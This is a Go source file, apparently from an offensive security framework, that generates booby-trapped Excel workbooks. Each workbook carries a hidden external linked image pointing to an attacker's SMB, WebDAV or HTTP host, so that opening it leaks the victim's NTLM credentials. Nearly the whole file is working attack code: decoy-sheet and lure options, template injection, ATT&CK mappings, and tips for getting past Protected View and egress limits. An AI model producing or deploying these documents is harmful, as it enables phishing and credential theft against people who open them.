// Package xlsxweapon builds forced-authentication Office documents (T1187) by
// planting an EXTERNAL, off-screen linked image inside an .xlsx (OOXML) file.
//
// When the target opens the workbook, Excel resolves the linked image from the
// attacker-controlled location. Over UNC/SMB (or WebDAV) that resolution
// carries the user's NTLM credentials to the attacker; over HTTP it is at
// minimum a beacon / basic-auth prompt surface. This is the "ExcelCoon"
// technique reimplemented in pure Go (no python, no Office COM): the drawing
// relationship carries Target="\\host\share\img.png" TargetMode="External".
//
// Two modes of operation:
//   - Generate: build a fresh, minimal, valid workbook from scratch (a decoy
//     sheet the operator can title) with the linked image already planted.
//   - Inject: weaponize an operator-supplied .xlsx template (best effort — the
//     common "worksheet has no existing drawing" case; see RestGaps).
//
// This is an operator-side (controller) capability. It produces a payload; the
// forced-auth only *fires* when a victim opens the file — so it is planning /
// resource development, not execution, and is surfaced as PLANNED in the
// ATT&CK matrix rather than performed.
package xlsxweapon

import (
	"archive/zip"
	"bytes"
	"errors"
	"fmt"
	"regexp"
	"strings"
)

// Mode selects how the external target is expressed inside the relationship.
type Mode string

const (
	// ModeSMB — a UNC path (\\host\share\file). Excel resolves it over SMB and
	// leaks NTLM. The classic forced-auth channel on an internal network.
	ModeSMB Mode = "smb"
	// ModeWebDAV — a UNC path with an @port suffix (\\host@80\path or
	// \\host@SSL@443\path) that Windows routes over the WebClient (WebDAV/HTTP),
	// so it works egress-friendly through proxies and leaks NTLM over HTTP.
	ModeWebDAV Mode = "webdav"
	// ModeHTTP — a plain http(s):// URL. No NTLM by itself, but a reliable
	// open-beacon / canary and a basic-auth prompt surface.
	ModeHTTP Mode = "http"
)

// Options configures a weaponization run.
type Options struct {
	Mode  Mode   // smb | webdav | http (default smb)
	Host  string // attacker host / IP (required), e.g. 10.10.14.7 or evil.example.com
	Path  string // remote path to the "image", forward-slash form (default per mode)
	HTTPS bool   // webdav: use @SSL@443; http: use https://

	// SheetName / LureText only apply to Generate (the decoy sheet). Injecting
	// into a template leaves the template's own content intact.
	SheetName string // decoy tab name (default "Sheet1")
	LureText  string // a single decoy cell value in A1 (optional)
}

// hostRe rejects obviously bogus hosts (whitespace, backslashes, control chars).
var hostRe = regexp.MustCompile(`^[A-Za-z0-9._:\-\[\]]+$`)

func (o *Options) normalize() error {
	if o.Mode == "" {
		o.Mode = ModeSMB
	}
	o.Host = strings.TrimSpace(o.Host)
	if o.Host == "" {
		return errors.New("host is required (attacker IP or hostname the target will authenticate to)")
	}
	if !hostRe.MatchString(o.Host) {
		return fmt.Errorf("host %q looks invalid (use a bare IP/hostname, no scheme, no backslashes)", o.Host)
	}
	switch o.Mode {
	case ModeSMB, ModeWebDAV, ModeHTTP:
	default:
		return fmt.Errorf("unknown mode %q (want smb, webdav or http)", o.Mode)
	}
	if strings.TrimSpace(o.SheetName) == "" {
		o.SheetName = "Sheet1"
	}
	return nil
}

// Target renders the external relationship Target string for the chosen mode.
// Empty Path falls back to a benign-looking default per mode.
func (o *Options) Target() string {
	path := strings.TrimSpace(o.Path)
	switch o.Mode {
	case ModeHTTP:
		if path == "" {
			path = "cdn/logo.png"
		}
		scheme := "http"
		if o.HTTPS {
			scheme = "https"
		}
		return scheme + "://" + o.Host + "/" + strings.TrimPrefix(path, "/")
	case ModeWebDAV:
		if path == "" {
			path = "cdn/logo.png"
		}
		hostPart := o.Host + "@80"
		if o.HTTPS {
			hostPart = o.Host + "@SSL@443"
		}
		return `\\` + hostPart + `\` + toBackslash(path)
	default: // SMB / UNC
		if path == "" {
			path = "share/logo.png"
		}
		return `\\` + o.Host + `\` + toBackslash(path)
	}
}

func toBackslash(p string) string {
	p = strings.TrimPrefix(strings.TrimPrefix(p, "/"), `\`)
	return strings.ReplaceAll(p, "/", `\`)
}

// Filename suggests a download name for the produced workbook.
func (o *Options) Filename() string {
	base := slug(o.SheetName)
	if base == "" {
		base = "document"
	}
	return base + ".xlsx"
}

func slug(s string) string {
	var b strings.Builder
	for _, r := range strings.ToLower(strings.TrimSpace(s)) {
		switch {
		case r >= 'a' && r <= 'z', r >= '0' && r <= '9':
			b.WriteRune(r)
		case r == ' ' || r == '-' || r == '_':
			b.WriteByte('_')
		}
	}
	return strings.Trim(b.String(), "_")
}

// Techniques are the ATT&CK IDs this capability maps to (surfaced in the
// Attack-Flow preset node + matrix). Forced Authentication is the core; the
// document itself is a spearphishing-attachment / user-execution lure and, over
// SMB/WebDAV, an adversary-in-the-middle credential capture.
func Techniques() []string {
	return []string{"T1187", "T1566.001", "T1204.002", "T1557.001", "T1598.002"}
}

// RestGaps is the honesty surface: what this does NOT do.
func RestGaps() []string {
	return []string{
		"Fires only on open in a client that resolves linked images (desktop Excel). Excel Online / LibreOffice / macOS Excel may not leak NTLM.",
		"NTLM leak over SMB needs outbound 445 to the attacker; WebDAV mode (@80 / @SSL@443) tunnels over HTTP via the WebClient service, which must be running/startable on the victim.",
		"Modern Office may show Protected View / a security prompt for files from the internet (MOTW); best delivered as an internal/trusted-zone attachment.",
		"HTTP mode is a beacon/basic-auth surface only — it does NOT by itself capture NTLM.",
		"Capturing the leaked hash is out of scope here — run a responder/relay listener (e.g. this framework's `relay capture`) at the attacker host.",
		"Inject mode is best-effort: a template whose first worksheet already carries a drawing is rejected (would need relationship-id merging) — use Generate or a drawing-free template.",
	}
}

// Generate builds a fresh, minimal, valid .xlsx containing a decoy sheet and
// the planted external linked image. Returns the workbook bytes.
func Generate(o Options) ([]byte, error) {
	if err := o.normalize(); err != nil {
		return nil, err
	}
	target := o.Target()

	var buf bytes.Buffer
	zw := zip.NewWriter(&buf)
	add := func(name, body string) error {
		w, err := zw.Create(name)
		if err != nil {
			return err
		}
		_, err = w.Write([]byte(body))
		return err
	}

	parts := []struct{ name, body string }{
		{"[Content_Types].xml", contentTypesXML},
		{"_rels/.rels", rootRelsXML},
		{"docProps/core.xml", coreXML},
		{"docProps/app.xml", appXML},
		{"xl/workbook.xml", workbookXML(o.SheetName)},
		{"xl/_rels/workbook.xml.rels", workbookRelsXML},
		{"xl/styles.xml", stylesXML},
		{"xl/worksheets/sheet1.xml", sheetXML(o.LureText)},
		{"xl/worksheets/_rels/sheet1.xml.rels", sheetRelsXML},
		{"xl/drawings/drawing1.xml", drawingXML},
		{"xl/drawings/_rels/drawing1.xml.rels", drawingRelsXML(target)},
	}
	for _, p := range parts {
		if err := add(p.name, p.body); err != nil {
			return nil, err
		}
	}
	if err := zw.Close(); err != nil {
		return nil, err
	}
	return buf.Bytes(), nil
}
